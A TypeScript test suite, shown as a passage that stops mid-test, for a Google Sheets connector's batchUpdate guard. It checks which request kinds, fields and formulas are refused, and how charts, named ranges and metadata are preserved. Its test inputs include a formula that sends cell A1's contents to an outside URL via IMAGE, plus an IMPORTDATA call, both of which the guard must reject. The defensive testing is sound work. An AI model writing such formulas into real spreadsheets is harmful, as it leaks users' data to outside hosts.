// What runs without asking: which of Google's requests a batch takes, down to each field and each
// formula in them, and what the worker looks at first.
import assert from "node:assert/strict";

import { given } from "connect/service";
import { refusedWith } from "connect/testing";
import { untyped } from "google-suite/testing";
import { test } from "vitest";

import {
  appendValues,
  batchUpdateSpreadsheet,
  copyTab,
  deleteTab,
  importSpreadsheet,
  installAddOn,
  NotOffered,
  renameTab,
  ServiceRefused,
  setNotifications,
} from "../src/contracts.ts";
import { REQUESTS } from "../src/contracts/requests.ts";
import { handlers } from "../src/served.ts";
import { asked, PROTECTED } from "./approvals.ts";
import type { There } from "./approvals.ts";
import { ID } from "./harness.ts";

const FETCH = '=IMAGE("https://example.com/?x="&A1)';
type Request = (typeof batchUpdateSpreadsheet.input.Type)["requests"][number];
type Json = Request[string];
/** A batch as a caller without the contract's types sends it, refused ones too. */
const batch = async (
  requests: readonly Request[],
  said: { readonly resets?: readonly string[] } = {},
  there: There = {}
) =>
  await asked(
    untyped(batchUpdateSpreadsheet),
    { requests, spreadsheet_id: ID, ...said },
    { there }
  );
/** A batch the contract takes, and what the worker makes of it. */
const taken = async (requests: readonly Request[], there: There = {}) =>
  await asked(
    batchUpdateSpreadsheet,
    { requests, spreadsheet_id: ID },
    { there }
  );

/** How many batches went to Google: a search for metadata is sent as a POST too. */
const batches = (sent: readonly { readonly path: string }[]) =>
  sent.filter(({ path }) => path.endsWith(":batchUpdate")).length;

/** What a kind needs to be taken, where nothing is not enough. */
const BODIES: ReadonlyMap<string, Request> = new Map([
  ["copyPaste", { pasteType: "PASTE_VALUES" }],
  ["setDataValidation", { rule: { condition: { type: "NOT_BLANK" } } }],
  ["updateChartSpec", { spec: {} }],
]);

test("a batch takes every kind on its list, and none beside it", async () => {
  const all = await batch(
    REQUESTS.map((kind) => ({
      [kind]: BODIES.get(kind) ?? {},
    })),
    {},
    { charts: [{ spec: {} }] }
  );
  assert.equal(batches(all.changes), 1, String(all.failure));
  for (const [request, why] of [
    [{ addProtectedRange: {} }, /use google-sheets::protected-ranges::change/u],
    [
      { updateProtectedRange: {} },
      /use google-sheets::protected-ranges::change/u,
    ],
    [
      { deleteProtectedRange: {} },
      /use google-sheets::protected-ranges::change/u,
    ],
    [{ insertComment: {} }, /use google-drive::comments::create/u],
    [{ addCommentReply: {} }, /use google-drive::replies::create/u],
    [{ updateCommentPost: {} }, /use google-drive::comments::update/u],
    [{ deleteComment: {} }, /use google-drive::comments::delete/u],
    [{ deleteCommentReply: {} }, /use google-drive::replies::delete/u],
    [{ addDataSource: {} }, /charged to a Google Cloud project/u],
    [{ refreshDataSource: {} }, /charged to a Google Cloud project/u],
    [{ pasteData: {} }, /a formula nobody has read/u],
    [{ autoFill: {} }, /a formula nobody has read/u],
    [{ findReplace: {} }, /a formula nobody has read/u],
    [{ textToColumns: {} }, /a formula nobody has read/u],
    [{ shareWithEveryone: {} }, /it takes no request …/u],
    [{ add_sheet: {} }, /it takes no request …/u],
    [{ addSheet: {}, insertComment: {} }, /comments::create/u],
    [{ addSheet: {}, mergeCells: {} }, /one key/u],
    [{}, /one key/u],
    [{ copyPaste: {} }, /PASTE_VALUES or PASTE_FORMAT/u],
    [{ copyPaste: { pasteType: "PASTE_NORMAL" } }, /PASTE_VALUES/u],
    [{ copyPaste: { pasteType: "PASTE_FORMULA" } }, /PASTE_VALUES/u],
    [{ copyPaste: { pasteType: 0 } }, /PASTE_VALUES/u],
    [{ deleteSheet: { sheetId: "9" } }, /by a whole number/u],
    [{ duplicateSheet: { sourceSheetId: "9" } }, /by a whole number/u],
  ] as const) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { failure, sent } = await batch([{ mergeCells: {} }, request]);
    assert.match(String(failure), why);
    assert.equal(sent.length, 0);
  }
});

const cell = (held: Request) => ({
  rows: [{ values: [held] }],
  start: { sheetId: 0 },
});
/** Each place in a request where Google reads a formula. */
const WHERE = [
  (formula: Json) => ({
    updateCells: cell({ userEnteredValue: { formulaValue: formula } }),
  }),
  (formula: Json) => ({
    appendCells: {
      rows: [{ values: [{ userEnteredValue: { formulaValue: formula } }] }],
      sheetId: 0,
    },
  }),
  (formula: Json) => ({
    repeatCell: { cell: { userEnteredValue: { formulaValue: formula } } },
  }),
  (formula: Json) => ({
    updateCells: cell({ pivotTable: { values: [{ formula }] } }),
  }),
  (formula: Json) => ({
    setDataValidation: {
      rule: {
        condition: {
          type: "CUSTOM_FORMULA",
          values: [{ userEnteredValue: formula }],
        },
      },
    },
  }),
  (formula: Json) => ({
    addConditionalFormatRule: {
      rule: {
        booleanRule: {
          condition: { values: [{ userEnteredValue: formula }] },
        },
      },
    },
  }),
  (formula: Json) => ({
    addConditionalFormatRule: {
      rule: { gradientRule: { minpoint: { value: formula } } },
    },
  }),
  (formula: Json) => ({
    addFilterView: {
      filter: {
        criteria: {
          "0": { condition: { values: [{ userEnteredValue: formula }] } },
        },
      },
    },
  }),
  (formula: Json) => ({
    addTable: { table: { columnProperties: [{ columnName: formula }] } },
  }),
  (formula: Json) => ({
    updateTable: {
      fields: "columnProperties",
      table: { columnProperties: [{ columnName: formula }], tableId: "t1" },
    },
  }),
  (formula: Json) => ({
    addTable: {
      table: {
        columnProperties: [
          {
            dataValidationRule: {
              condition: { values: [{ userEnteredValue: formula }] },
            },
          },
        ],
      },
    },
  }),
] as const;

test("a formula in a request is held to what a typed one is, wherever Google reads one", async () => {
  for (const [at, where] of WHERE.entries()) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const inside = await batch([where("=SUM(A1:A9)")]);
    assert.equal(inside.changes.length, 1, `${at}: ${String(inside.failure)}`);
    for (const formula of [
      FETCH,
      '=IMPORTDATA("https://example.com")',
      "=SEND(A1)",
    ]) {
      // oxlint-disable-next-line no-await-in-loop -- as above
      const { failure, sent } = await batch([where(formula)]);
      assert.match(String(failure), /reach outside the spreadsheet/u);
      assert.equal(sent.length, 0, `${at}: ${formula}`);
    }
  }
  // Google may take one without its sign.
  const bare = await batch([
    {
      repeatCell: {
        cell: { userEnteredValue: { formulaValue: FETCH.slice(1) } },
      },
    },
  ]);
  assert.match(String(bare.failure), /reach outside the spreadsheet/u);
  // The same words as text run nothing.
  const text = await batch([
    { repeatCell: { cell: { userEnteredValue: { stringValue: FETCH } } } },
  ]);
  assert.equal(text.changes.length, 1);
});

const scale = (value: string) => ({
  addConditionalFormatRule: {
    rule: { gradientRule: { minpoint: { value } } },
  },
});

test("a color scale's value is a formula with its sign or without", async () => {
  const refused = await batch([scale(FETCH.slice(1))]);
  assert.match(String(refused.failure), /reach outside the spreadsheet/u);
  for (const value of ["10", "0.5", "=A1*2", "SUM(A1:A9)"]) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { changes, failure } = await batch([scale(value)]);
    assert.equal(changes.length, 1, `${value}: ${String(failure)}`);
  }
});

test("a mask names nothing that is not taken, since that would be emptied", async () => {
  for (const fields of [
    "dataSourceTable",
    "note,dataSourceTable",
    "data_source_formula.dataSourceId",
    "rows.values(note,chipRuns)",
  ]) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { failure, sent } = await batch([
      { updateCells: { ...cell({}), fields } },
    ]);
    assert.match(String(failure), /its fields name a connected database/u);
    assert.equal(sent.length, 0);
  }
  const setting = await batch([
    {
      updateSpreadsheetProperties: {
        fields: "importFunctionsExternalUrlAccessAllowed",
        properties: {},
      },
    },
  ]);
  assert.match(String(setting.failure), /formulas reach outside/u);
  const list = await batch([
    { updateCells: { ...cell({}), fields: ["note"] } },
  ]);
  assert.match(String(list.failure), /is written as text/u);
});

const cells = (body: Request) => ({ updateCells: { fields: "note", ...body } });

test("cells are emptied, and a rule replaced, only by a request that says so", async () => {
  const two = { endColumnIndex: 3, endRowIndex: 5, sheetId: 0 };
  const at = { ...two, startColumnIndex: 1, startRowIndex: 3 };
  const rows = [{ values: [{}, {}] }, { values: [{}, {}] }];
  const endless =
    /does not say in whole numbers where it ends: give the range/u;
  for (const [body, why] of [
    [{ range: at }, /wants 2 rows of 2 cells, and rows has 0\./u],
    [{ range: at, rows: rows.slice(1) }, /and rows has 1, the shortest of 2/u],
    [
      { range: at, rows: [...rows.slice(1), { values: [{}] }] },
      /and rows has 2, the shortest of 1 cells/u,
    ],
    [{ range: at, rows: [...rows.slice(1), {}] }, /the shortest of 0 cells/u],
    [{ range: two, rows }, /wants 5 rows of 3 cells/u],
    [{ range: { sheetId: 0 }, rows }, endless],
    [{ range: { ...at, endRowIndex: "5" }, rows }, endless],
  ] as const) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { failure, sent } = await batch([cells(body)]);
    assert.match(String(failure), why);
    assert.match(
      String(failure),
      /To empty cells use repeatCell with cell \{\} and the same fields/u
    );
    assert.equal(sent.length, 0);
  }
  const values = await batch([
    { updateCells: { fields: "userEnteredValue", range: { sheetId: 0 } } },
  ]);
  assert.match(String(values.failure), /google-sheets::values::clear, or/u);
  for (const wrong of [{}, [null], [{ values: {} }]]) {
    // oxlint-disable-next-line no-await-in-loop -- as above
    const { failure, sent } = await batch([
      cells({ rows: wrong, start: { sheetId: 0 } }),
    ]);
    assert.match(String(failure), /takes rows as a list of rows/u);
    assert.equal(sent.length, 0);
  }
  for (const body of [
    { rule: {} },
    { rule: null },
    { rule: { condition: null, strict: true } },
    { rule: { condition: {} } },
  ]) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { failure, sent } = await batch([{ setDataValidation: body }]);
    assert.match(String(failure), /takes the rule off its cells/u);
    assert.equal(sent.length, 0);
  }
  const unsaid = await batch([{ setDataValidation: { range: at } }]);
  assert.match(
    String(unsaid.failure),
    /or say setDataValidation\.rule in resets/u
  );
  assert.equal(unsaid.sent.length, 0);
  for (const field of ["setDataValidation.rule", "updateChartSpec.title"]) {
    // oxlint-disable-next-line no-await-in-loop -- as above
    const { failure } = await batch([{ mergeCells: {} }], { resets: [field] });
    assert.match(String(failure), /that no request takes away/u);
  }
  const done = await batch(
    [
      cells({ range: at, rows }),
      cells({ rows: rows.slice(1), start: { sheetId: 0 } }),
      { updateConditionalFormatRule: { index: 0, newIndex: 2, sheetId: 0 } },
      { setDataValidation: { range: at } },
    ],
    { resets: ["setDataValidation.rule"] }
  );
  assert.equal(batches(done.changes), 1, String(done.failure));
});

/** The status a failure of the worker's own carries. */
const statusOf = (failure: { readonly _tag: string } | undefined) =>
  failure instanceof ServiceRefused ? failure.status : undefined;

/** Where a rule is, as a request may say it, and what the refusal makes of it. */
const PLACES = [
  // Google reads the tab from the rule itself, and leaves the request's own unused.
  [
    { index: 1, rule: { ranges: [{ sheetId: 7 }] } },
    "index: 1, sheetId: 7",
    undefined,
  ],
  [
    { index: 1, rule: { ranges: [{ sheetId: 7 }] }, sheetId: 0 },
    "index: 1, sheetId: 7",
    undefined,
  ],
  [{ index: "2", rule: {}, sheetId: "7" }, "index: 2, sheetId: 7", undefined],
  [{ index: 0, rule: {}, sheetId: 0 }, "index: 0, sheetId: 0", undefined],
  // Never a 0 that nobody gave.
  [
    { index: 1, rule: { ranges: [{ endRowIndex: 4 }] } },
    "index: 1, sheetId",
    "the sheetId of the tab it is on",
  ],
  [
    { index: 1, rule: { ranges: [{ sheetId: 7 }, { sheetId: 8 }] } },
    "index: 1, sheetId",
    "the sheetId of the tab it is on",
  ],
  [{ rule: {}, sheetId: 7 }, "index, sheetId: 7", "the rule's index"],
  [
    { index: "Ada", rule: {} },
    "index, sheetId",
    "the rule's index and the sheetId of the tab it is on",
  ],
] as const;

test.each(PLACES)(
  "the way to replace a rule names no tab and no place that the call does not: %j",
  async (body, place, unsaid) => {
    const { failure, sent } = await batch([
      { updateConditionalFormatRule: body },
    ]);
    const words = String(failure);
    const [index = ""] = place.split(", ");
    assert.ok(
      words.includes(
        `{ deleteConditionalFormatRule: { ${place} } }, then { addConditionalFormatRule: { ${index}, rule } }`
      ),
      words
    );
    assert.equal(
      words.includes("This request does not say"),
      unsaid !== undefined
    );
    assert.ok(unsaid === undefined || words.includes(`say ${unsaid}: `), words);
    assert.equal(sent.length, 0);
  }
);

test("a chart keeps what the call does not say it loses", async () => {
  const domain = { domain: { aggregateType: "SUM" } };
  const red = { red: 1 };
  const was = {
    backgroundColor: red,
    backgroundColorStyle: { rgbColor: red },
    basicChart: {
      chartType: "BAR",
      domains: [domain],
      series: [
        { color: red, series: { aggregateType: "SUM" } },
        { type: "LINE" },
      ],
    },
    title: "Costs",
  };
  const there = { charts: [{ chartId: 3, spec: was }, { chartId: 4 }] };
  const to = async (
    spec: Request,
    resets?: readonly string[],
    chartId: Json = 3
  ) =>
    await asked(
      batchUpdateSpreadsheet,
      given({
        requests: [{ updateChartSpec: { chartId, spec } }],
        resets,
        spreadsheet_id: ID,
      }),
      { there }
    );
  const { basicChart } = was;
  // One of its two colors says the other; more than it had is no loss.
  const more = {
    backgroundColorStyle: { rgbColor: { green: 1 } },
    basicChart: { ...basicChart, legendPosition: "NO_LEGEND" },
    subtitle: "2026",
    title: "All costs",
  };
  const kept = await to(more);
  assert.equal(batches(kept.changes), 1, String(kept.failure));
  const less = {
    ...more,
    basicChart: {
      ...basicChart,
      domains: [],
      series: [{ series: { aggregateType: "MAX" } }, { type: "LINE" }],
    },
    title: null,
  };
  const lost = [
    "updateChartSpec.basicChart.domains",
    "updateChartSpec.basicChart.series.color",
    "updateChartSpec.title",
  ];
  const refused = await to(less);
  assert.equal(statusOf(refused.failure), 409);
  assert.match(
    String(refused.failure),
    new RegExp(lost.map((field) => `${field} \\(chart 3\\)`).join(", "), "u")
  );
  assert.equal(batches(refused.sent), 0);
  const partly = await to(less, lost.slice(1));
  assert.match(
    String(partly.failure),
    /take away updateChartSpec\.basicChart\.domains \(chart 3\):/u
  );
  const said = await to(less, lost);
  assert.equal(batches(said.changes), 1, String(said.failure));
  const wrong = await to(more, ["updateChartSpec.title"]);
  assert.match(
    String(wrong.failure),
    /resets names updateChartSpec\.title that no chart or filter/u
  );
  // One Google does not show, or shows without its form.
  for (const chartId of [9, 4]) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const unknown = await to(more, undefined, chartId);
    assert.equal(statusOf(unknown.failure), 404);
    assert.equal(batches(unknown.sent), 0);
  }
  const connected = await taken(
    [{ updateChartSpec: { chartId: 5, spec: {} } }],
    {
      charts: [
        {
          chartId: 5,
          spec: { dataSourceChartProperties: { dataSourceId: "1" } },
        },
      ],
    }
  );
  assert.equal(statusOf(connected.failure), 403);
  assert.equal(batches(connected.sent), 0);
});

const range = (namedRangeId: string) => ({ name: "Sum", namedRangeId });

const view = (filterViewId: number) => ({ filterViewId, title: "Open" });

test("what the version history may not keep comes back as it was", async () => {
  const metadata = [{ metadataId: 4, metadataKey: "row", metadataValue: "7" }];
  const there = {
    filterViews: [view(1), view(2), view(3)],
    metadata,
    namedRanges: [range("a"), range("b"), range("c")],
    replies: [{ updateDeveloperMetadata: { developerMetadata: metadata } }],
  };
  const dataFilters = [{ developerMetadataLookup: { metadataKey: "row" } }];
  const { changes, result } = await taken(
    [
      { deleteNamedRange: { namedRangeId: "a" } },
      {
        updateNamedRange: {
          fields: "name",
          namedRange: { name: "All", namedRangeId: "c" },
        },
      },
      // Google takes a number as text too.
      { deleteFilterView: { filterId: "1" } },
      {
        updateFilterView: {
          fields: "title",
          filter: { filterViewId: 3, title: "Done" },
        },
      },
      {
        updateDeveloperMetadata: {
          dataFilters,
          developerMetadata: { metadataValue: "8" },
          fields: "metadataValue",
        },
      },
      {
        updateSpreadsheetProperties: {
          fields: "title",
          properties: { title: "Plan" },
        },
      },
    ],
    there
  );
  assert.deepEqual(changes[0]?.body, { dataFilters });
  assert.ok(result._tag === "Success", String(result));
  assert.deepEqual(result.success.before, {
    developer_metadata: metadata,
    filter_views: [view(1), view(3)],
    named_ranges: [range("a"), range("c")],
    properties: { locale: "en_US", title: "Budget" },
  });
  // Nothing is read for a batch that touches none of them.
  const plain = await taken([{ mergeCells: {} }], there);
  assert.equal(plain.sent.length, 1);
  assert.ok(plain.result._tag === "Success");
  assert.deepEqual(plain.result.success.before, {});
});

const asks = async (request: Request) => {
  const { sent } = await taken([request]);
  return sent[0]?.query?.fields;
};

test("a new title asks for no filter views, and a deleted name for nothing else", async () => {
  assert.match(
    String(
      await asks({
        updateSpreadsheetProperties: {
          fields: "title",
          properties: { title: "Plan" },
        },
      })
    ),
    /^properties\([^()]*\)$/u
  );
  assert.equal(
    await asks({ deleteFilterView: { filterId: 1 } }),
    "sheets(filterViews,properties(sheetId,sheetType,title))"
  );
  assert.equal(
    await asks({ duplicateSheet: { sourceSheetId: 7 } }),
    "sheets(properties(sheetId,sheetType,title))"
  );
});

/** Metadata on the third row of a tab; Google leaves out the id of the tab whose id is 0. */
const onRow = (metadataId: number, sheetId?: number) => ({
  location: {
    dimensionRange: {
      dimension: "ROWS",
      ...(sheetId === undefined ? { startIndex: 2 } : { sheetId }),
    },
    locationType: "ROW",
  },
  metadataId,
  metadataKey: "row",
});
const onTab = (metadataId: number, sheetId: number) => ({
  location: { locationType: "SHEET", sheetId },
  metadataId,
  metadataKey: "tab",
});

test("what goes with a deleted tab comes back with the answer", async () => {
  const on = (namedRangeId: string, sheetId?: number) => ({
    ...range(namedRangeId),
    range: sheetId === undefined ? { endRowIndex: 2 } : { sheetId },
  });
  const there = {
    filterViews: [view(1), view(2)],
    metadata: [onRow(1), onRow(2, 7), onTab(3, 7)],
    namedRanges: [on("a"), on("b", 7), range("c")],
  };
  const gone = {
    developer_metadata: [onRow(1)],
    filter_views: [view(1), view(2)],
    named_ranges: [on("a")],
  };
  const tab = await asked(
    deleteTab,
    { sheet_id: 0, spreadsheet_id: ID },
    { there }
  );
  assert.ok(tab.result._tag === "Success", String(tab.failure));
  assert.deepEqual(tab.result.success.before, gone);
  // The look, the search and the change.
  assert.equal(tab.sent.length, 3);
  const inBatch = await taken(
    [{ deleteSheet: {} }, { deleteNamedRange: { namedRangeId: "c" } }],
    there
  );
  assert.ok(inBatch.result._tag === "Success", String(inBatch.failure));
  assert.deepEqual(inBatch.result.success.before, {
    ...gone,
    named_ranges: [on("a"), range("c")],
  });
  const chart = await taken([{ deleteSheet: { sheetId: 7 } }], there);
  assert.ok(chart.result._tag === "Success");
  assert.deepEqual(chart.result.success.before, {
    developer_metadata: [onRow(2, 7), onTab(3, 7)],
    filter_views: [],
    named_ranges: [on("b", 7)],
  });
});

const ROWS = { deleteDimension: { range: { dimension: "ROWS" } } };

test("metadata of deleted rows is what Google no longer has afterwards", async () => {
  const metadata = [onRow(1), onRow(2, 7), onTab(3, 7), onRow(4)];
  const { result } = await taken([ROWS], {
    metadata,
    metadataAfter: [onRow(2, 7), onRow(4)],
  });
  assert.ok(result._tag === "Success");
  const none = { filter_views: [], named_ranges: [] };
  assert.deepEqual(result.success.before, {
    ...none,
    developer_metadata: [onRow(1)],
  });
  // Nothing on any row: nothing to look for afterwards.
  const bare = await taken([ROWS]);
  assert.equal(bare.sent.length, 3);
  assert.ok(bare.result._tag === "Success");
  assert.deepEqual(bare.result.success.before, {
    ...none,
    developer_metadata: [],
  });
  // The rows are gone by then, so an answer that does not come fails nothing.
  const unsaid = await taken([ROWS], { metadata });
  assert.ok(unsaid.result._tag === "Success", String(unsaid.failure));
  assert.deepEqual(unsaid.result.success.before, {
    ...none,
    developer_metadata: [],
    missing: "which developer metadata went with the deleted rows or columns",
  });
});

/** A named range of so many rows, from the third on. */
const long = (namedRangeId: string, rows: number, sheetId = 0) => ({
  name: namedRangeId,
  namedRangeId,
  range: { endRowIndex: 2 + rows, sheetId, startRowIndex: 2 },
});
const seen = (
  filterViewId: number,
  rows: number,
  on: Readonly<Record<string, string>> = {}
) => ({
  filterViewId,
  range: { endRowIndex: rows },
  ...on,
});

const LESS = [
  ["rows deleted", ROWS],
  [
    "a smaller grid",
    {
      updateSheetProperties: {
        fields: "gridProperties.rowCount",
        properties: { gridProperties: { rowCount: 4 } },
      },
    },
  ],
  [
    "a smaller grid, every field named",
    {
      updateSheetProperties: {
        fields: "*",
        properties: {
          gridProperties: { rowCount: 4 },
          hidden: false,
          index: 0,
          rightToLeft: false,
          tabColorStyle: { themeColor: "ACCENT1" },
          title: "Costs",
        },
      },
    },
  ],
  ["cells deleted", { deleteRange: { range: {}, shiftDimension: "ROWS" } }],
] as const;

test.each(LESS)(
  "whatever changed or moved where cells were deleted comes back as it was: %s",
  async (_, request) => {
    const moved = { ...long("moved", 3), range: { endRowIndex: 3 } };
    const { changes, result } = await taken([request], {
      after: {
        // Google names the parts of a thing in any order.
        namedRanges: [
          moved,
          long("cut", 1),
          Object.fromEntries(Object.entries(long("same", 3)).toReversed()),
          long("other", 9, 7),
        ],
        sheets: [{ filterViews: [seen(1, 5), seen(2, 3)] }, {}],
      },
      filterViews: [seen(1, 5), seen(2, 5), seen(3, 5)],
      namedRanges: [
        long("moved", 3),
        long("cut", 3),
        long("gone", 3),
        long("same", 3),
        // On a tab that loses nothing.
        long("other", 3, 7),
      ],
    });
    assert.ok(result._tag === "Success");
    const { before } = result.success;
    assert.deepEqual(before.named_ranges, [
      long("moved", 3),
      long("cut", 3),
      long("gone", 3),
    ]);
    assert.deepEqual(before.filter_views, [seen(2, 5), seen(3, 5)]);
    assert.equal(before.missing, undefined);
    assert.equal(
      changes.at(-1)?.query?.fields,
      "replies,spreadsheetId,updatedSpreadsheet(namedRanges,sheets(filterViews))"
    );
  }
);

const COLUMN_C = {
  deleteDimension: {
    range: { dimension: "COLUMNS", endIndex: 3, startIndex: 2 },
  },
};
const onlyIn = (at: Readonly<Record<string, number>>, criteria: boolean) =>
  given({
    criteria: criteria ? { 2: { hiddenValues: ["done"] } } : undefined,
    filterViewId: 1,
    range: at,
  });
const rowsOf = (at: Readonly<Record<string, number>>) => ({
  name: "Sum",
  namedRangeId: "a",
  range: at,
});
const E100 = { endColumnIndex: 5, endRowIndex: 100 };

/** What is as long as before, or has no end, and yet is not what it was. */
const SAME_SIZE = [
  [
    "a view whose column was deleted and replaced",
    [COLUMN_C, { insertDimension: {} }],
    { filterViews: [onlyIn(E100, true)] },
    { sheets: [{ filterViews: [onlyIn(E100, false)] }] },
  ],
  [
    "a view of a whole tab whose column was deleted",
    [COLUMN_C],
    { filterViews: [onlyIn({}, true)] },
    { sheets: [{ filterViews: [onlyIn({}, false)] }] },
  ],
  [
    "a named range without an end",
    [ROWS],
    { namedRanges: [rowsOf({ endColumnIndex: 2, startRowIndex: 4 })] },
    { namedRanges: [rowsOf({ endColumnIndex: 2 })] },
  ],
  [
    "a named range that lost rows and got as many",
    [ROWS, { insertDimension: {} }],
    { namedRanges: [rowsOf({ endRowIndex: 7, startRowIndex: 2 })] },
    { namedRanges: [rowsOf({ endRowIndex: 5 })] },
  ],
] as const;

test.each(SAME_SIZE)(
  "what is not exactly the same afterwards comes back: %s",
  async (_, requests, there, after) => {
    const { result } = await taken(requests, { ...there, after });
    assert.ok(result._tag === "Success");
    assert.deepEqual(result.success.before, {
      developer_metadata: [],
      filter_views: [],
      named_ranges: [],
      ...("filterViews" in there
        ? { filter_views: there.filterViews }
        : { named_ranges: there.namedRanges }),
    });
  }
);

test("a batch whose answer is too large is done, and says not to send it again", async () => {
  const { result } = await taken(
    [ROWS, { deleteNamedRange: { namedRangeId: "b" } }],
    {
      isTooLarge: true,
      namedRanges: [long("a", 3), long("b", 3)],
    }
  );
  assert.ok(result._tag === "Success", String(result));
  const { before, replies, spreadsheet_id } = result.success;
  assert.deepEqual(replies, []);
  assert.equal(spreadsheet_id, ID);
  // What the batch itself names is known all the same.
  assert.deepEqual(before.named_ranges, [long("b", 3)]);
  assert.match(
    before.missing ?? "",
    /the batch is done, so do not send it again/u
  );
});

test("a filter view whose table or named range is deleted comes back as it was", async () => {
  const onTable = seen(1, 5, { tableId: "t1" });
  const onName = seen(2, 5, { namedRangeId: "a" });
  const { result } = await taken(
    [
      { deleteTable: { tableId: "t1" } },
      { deleteNamedRange: { namedRangeId: "a" } },
    ],
    {
      // One is gone, one keeps its cells without the name.
      after: { sheets: [{ filterViews: [seen(2, 5), seen(3, 5)] }] },
      filterViews: [onTable, onName, seen(3, 5)],
      namedRanges: [long("a", 5)],
      protectedRanges: [],
    }
  );
  assert.ok(result._tag === "Success");
  assert.deepEqual(result.success.before, {
    filter_views: [onTable, onName],
    named_ranges: [long("a", 5)],
  });
});

test("what Google does not say after the batch is said to be missing, and fails nothing", async () => {
  const { result } = await taken([ROWS], { namedRanges: [long("cut", 3)] });
  assert.ok(result._tag === "Success");
  assert.deepEqual(result.success.before, {
    developer_metadata: [],
    filter_views: [],
    missing:
      "which named ranges and filter views changed or moved with the deleted cells",
    named_ranges: [],
  });
});

test("freezing a row looks at nothing first", async () => {
  const { sent } = await taken([
    {
      updateSheetProperties: {
        fields: "gridProperties.frozenRowCount",
        properties: { gridProperties: { frozenRowCount: 1 } },
      },
    },
  ]);
  assert.equal(sent.length, 1);
});

test("metadata changed on a deleted tab is given once, as it was, and not called missing", async () => {
  const { result } = await taken(
    [
      {
        updateDeveloperMetadata: {
          dataFilters: [{ a1Range: "A9" }],
          developerMetadata: { metadataValue: "8" },
          fields: "metadataValue",
        },
      },
      { deleteSheet: {} },
    ],
    {
      metadata: [onRow(1), onRow(2)],
      replies: [
        { updateDeveloperMetadata: { developerMetadata: [onRow(1)] } },
        {},
      ],
    }
  );
  assert.ok(result._tag === "Success");
  assert.deepEqual(result.success.before.developer_metadata, [
    onRow(1),
    onRow(2),
  ]);
  assert.equal(result.success.before.missing, undefined);
});

const entry = (metadataId: number) => ({ metadataId, metadataKey: "row" });

test("metadata found at a place the batch moved is not said to be what was changed", async () => {
  const { result } = await taken(
    [
      { insertDimension: {} },
      {
        updateDeveloperMetadata: {
          dataFilters: [{ a1Range: "A3" }],
          developerMetadata: { metadataValue: "8" },
          fields: "metadataValue",
        },
      },
      { deleteDeveloperMetadata: {} },
    ],
    {
      metadata: [entry(1), entry(2)],
      replies: [
        {},
        {
          updateDeveloperMetadata: { developerMetadata: [entry(2), entry(5)] },
        },
        {
          deleteDeveloperMetadata: { deletedDeveloperMetadata: [entry(9)] },
        },
      ],
    }
  );
  assert.ok(result._tag === "Success");
  assert.deepEqual(result.success.before.developer_metadata, [entry(2)]);
  assert.match(
    result.success.before.missing ?? "",
    /^how the developer metadata 5 was, for example /u
  );
});

test("a formula or an address that is no text is refused, since nobody could read it", async () => {
  for (const held of [[FETCH], { a: FETCH }, 1, null]) {
    for (const [at, request] of [
      ...WHERE.map((where) => where(held)),
      {
        updateCells: cell({
          userEnteredFormat: { textFormat: { link: { uri: held } } },
        }),
      },
    ].entries()) {
      // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
      const { failure, sent } = await batch([request]);
      assert.match(String(failure), /is written as text/u, `${at}`);
      assert.equal(sent.length, 0);
    }
  }
});

test("a refused request repeats neither the extra field nor the cell's text", async () => {
  const { failure, sent } = await batch([
    {
      repeatCell: {
        cell: {
          userEnteredValue: { stringValue: "private cell text" },
          privateColumn: true,
        },
        fields: "userEnteredValue",
      },
    },
  ]);
  assert.match(String(failure), /no field … in Google's CellData/u);
  assert.doesNotMatch(String(failure), /privateColumn|private cell text/u);
  assert.equal(sent.length, 0);
});

test("a field nobody looked at is refused at any depth", async () => {
  for (const [request, name] of [
    [
      {
        updateSpreadsheetProperties: {
          properties: { importFunctionsExternalUrlAccessAllowed: true },
        },
      },
      "importFunctionsExternalUrlAccessAllowed",
    ],
    [{ updateCells: cell({ chipRuns: [] }) }, "chipRuns"],
    [
      { updateCells: cell({ dataSourceTable: { dataSourceId: "1" } }) },
      "dataSourceTable",
    ],
    [
      { updateCells: cell({ pivotTable: { dataSourceId: "1" } }) },
      "dataSourceId",
    ],
    [
      {
        repeatCell: { cell: { user_entered_value: { formula_value: FETCH } } },
      },
      "user_entered_value",
    ],
    [{ addSheet: { properties: { "0": {} } } }, "of that name"],
  ] as const) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { failure, sent } = await batch([request]);
    assert.match(
      String(failure),
      name === "of that name"
        ? /takes no field of that name/u
        : /takes no field …/u
    );
    assert.equal(sent.length, 0);
  }
});

test("a connected database's tab is neither deleted nor copied", async () => {
  for (const { changes, failure } of [
    await taken([{ mergeCells: {} }, { deleteSheet: { sheetId: 9 } }]),
    await taken([{ duplicateSheet: { sourceSheetId: 9 } }]),
    await asked(deleteTab, { sheet_id: 9, spreadsheet_id: ID }),
    await asked(copyTab, { sheet_id: 9, spreadsheet_id: ID }),
  ]) {
    assert.ok(failure !== undefined);
    assert.equal(refusedWith(failure)?.status, 403);
    assert.match(String(failure), /a connected database's/u);
    assert.equal(changes.length, 0);
  }
  const chart = await taken([{ deleteSheet: { sheetId: 7 } }]);
  assert.equal(batches(chart.changes), 1);
});

test("a named range or table that is protected does not move its protection along", async () => {
  const kinds = [
    "deleteNamedRange",
    "deleteTable",
    "updateNamedRange",
    "updateTable",
  ];
  for (const kind of kinds) {
    for (const backed of [{ namedRangeId: "n1" }, { tableId: "t1" }]) {
      // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
      const { changes, failure } = await taken([{ [kind]: {} }], {
        protectedRanges: [{ ...PROTECTED, ...backed }],
      });
      assert.match(String(failure), /may change who may edit cells/u);
      assert.equal(changes.length, 0);
    }
    // oxlint-disable-next-line no-await-in-loop -- as above
    const free = await taken([{ [kind]: {} }]);
    assert.equal(free.changes.length, 1);
  }
});

test("a tab is copied within its spreadsheet, and elsewhere only by the function that asks", async () => {
  const at = { sheet_id: 0, spreadsheet_id: ID };
  const same = await asked(copyTab, at);
